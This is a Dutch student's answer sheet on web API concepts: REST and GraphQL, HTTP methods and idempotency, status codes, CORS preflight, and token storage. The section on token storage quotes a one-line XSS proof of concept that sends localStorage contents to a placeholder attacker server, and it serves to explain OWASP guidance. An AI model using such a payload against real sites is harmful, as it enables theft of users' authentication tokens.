# Open Vragen

## Vraag 1: REST & GraphQL

### Oorsprong en betekenis
**REST** staat voor **Representational State Transfer** en werd in **2000** geïntroduceerd door **Roy Fielding** in zijn doctoraatsthesis [*Architectural Styles and the Design of Network-based Software Architectures*](https://roy.gbiv.com/pubs/dissertation/fielding_dissertation.pdf).

### Kernprincipes
- **Stateless**: Je stuurt bij elk request authenticatiegegevens mee in de HTTP-headers (zoals een JWT bearer-token of een API-key), zodat de server niet hoeft te onthouden dat je ingelogd bent.
- **Client-server**: De frontend (Angular) en de backend zijn van elkaar gescheiden; de backend-server wordt via een API afgehandeld.
- **Uniform interface**: Een gestandaardiseerde manier om met de server te communiceren aan de hand van URL's, HTTP-methoden (verbs) en JSON.

### Alternatief: GraphQL
Ik zou **GraphQL** gebruiken omdat we met meerdere admins werken die in één enkel request meerdere resources tegelijk willen opvragen.

**Bronnen**
- [Roy Fielding (2000): Architectural Styles and the Design of Network-based Software Architectures](https://roy.gbiv.com/pubs/dissertation/fielding_dissertation.pdf)
- [Wikipedia: Representational state transfer](https://nl.wikipedia.org/wiki/Representational_state_transfer)
- [GraphQL: Officiële website](https://graphql.org/)
- [ByteByteGo: What is GraphQL?](https://bytebytego.com/guides/what-is-graphql/)

---

## Vraag 2: HTTP-methoden, Idempotency & Statuscodes

### Overzicht van de HTTP-methoden die wij gebruiken

| Methode | Safe | Idempotent | Typisch effect op serverstatus |
| --- | --- | --- | --- |
| `GET` | Ja | Ja | Leest een resource |
| `PUT` | Nee | Ja | Vervangt of maakt een resource aan op een exacte URI |
| `DELETE` | Nee | Ja | Verwijdert een resource |
| `PATCH` | Nee | Nee* | Past een resource gedeeltelijk aan |
| `POST` | Nee | Nee | Maakt meestal een nieuwe resource aan of triggert een actie |

### Idempotent
**Idempotent** betekent dat een bewerking hetzelfde effect heeft op de serverstatus, ongeacht of de code één keer of meerdere keren wordt uitgevoerd. Als een `DELETE`-request bijvoorbeeld twee keer binnenkomt, blijft het eindresultaat op de server hetzelfde (de resource is verwijderd). De tweede keer geeft een goed afgehandelde API meestal een `404 Not Found` terug omdat het ID niet meer bestaat, al kan een server zonder foutafhandeling crashen met een `500`-error. Ook al verschilt de statuscode (eerst `204`, daarna `404`), blijft `DELETE` dus toch idempotent.

### Verschil tussen `401` en `403`
- **`401 Unauthorized`**: De gebruiker is niet geauthenticeerd; de server weet niet wie je bent.
- **`403 Forbidden`**: De gebruiker is wel geauthenticeerd; de server weet wie je bent, maar de toegang blijft geweigerd (bijvoorbeeld door een verkeerde rol of onvoldoende rechten).

**Bron**
- [HTTP Cats](https://http.cat/)

---

## Vraag 3: CORS & Preflight-requests

### Waarom het in Insomnia wel werkt en in de browser niet
Je browser past extra beveiliging toe (CORS), terwijl een tool zoals Insomnia dat niet doet. De server op `localhost:3000` controleert of de Angular-applicatie toegang heeft tot de API; als dat niet het geval is, verbergt/blokkeert de browser de data.

### Werking van een preflight-request
Een CORS-preflightcontrole (een HTTP `OPTIONS`-request) verifieert of de server het CORS-protocol begrijpt en op de hoogte is van het verzoek. Als je bijvoorbeeld iets wilt verwijderen (`DELETE`), stuurt de browser eerst een `OPTIONS`-request om aan de server te vragen of dat mag, waarna de server controleert of de website die actie mag uitvoeren.

Afhankelijk van het type request wordt de preflight-request overgeslagen. Oudere servers zijn vaak niet gewend aan extra headers zoals `Authorization`-tokens; daarom stuurt de browser eerst een `OPTIONS`-preflight zonder body of extra gegevens voordat het eigenlijke request (zoals `PATCH` met het token) volgt, vergelijkbaar met eerst iets vragen aan de receptie voordat er naar je badge wordt gevraagd.

### Oplossingen
Om CORS-problemen op te lossen kun je:
- een **dev-server proxy** configureren (bijvoorbeeld in Angular), of
- de juiste **CORS-headers** instellen op de API.

**Bronnen**
- [DZone: Troubleshooting CORS in Node and Angular](https://dzone.com/articles/troubleshooting-cors-node-angular)
- [MDN: Preflight request](https://developer.mozilla.org/en-US/docs/Glossary/Preflight_request)
- [DEV: How to Avoid Triggering Preflight Requests](https://dev.to/marsou001/how-to-avoid-triggering-preflight-requests-325a)

---

## Vraag 4: Tokenopslag, XSS & `HttpOnly`-cookies

### Risico's van `localStorage` en `sessionStorage`
OWASP raadt het opslaan van authenticatietokens in `localStorage` of `sessionStorage` sterk af:

> "Do not store authentication tokens, session IDs, JWTs, refresh tokens, or any credential in `localStorage` or `sessionStorage`. These APIs are accessible to any JavaScript executing in the origin, so a single XSS vulnerability discloses every token. Use `HttpOnly; Secure; SameSite=Strict` cookies (preferred) or a Backend-for-Frontend (BFF) pattern."

Zoals in het artikel op Medium wordt samengevat:

> "...which is like storing your password in a text file."

Een volledig XSS-voorbeeld (Proof of Concept) om een JWT uit `localStorage` te stelen:

```html
<img src='https://<attacker-server>/yikes?jwt='+JSON.stringify(localStorage);'--!>
```

### Bescherming met `HttpOnly`-cookies en aandachtspunt bij CSRF

> "The `HttpOnly` cookie attribute instructs web browsers not to allow scripts (e.g. JavaScript or VBScript) an ability to access the cookies via the DOM `document.cookie` object."

> "However, if an XSS attack is combined with a CSRF attack, the requests sent to the web application will include the session cookie, as the browser always includes the cookies when sending requests."

**Bronnen**
- [OWASP: Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)
- [Medium: Stealing JWTs in localStorage via XSS](https://medium.com/redteam/stealing-jwts-in-localstorage-via-xss-6048d91378a0)
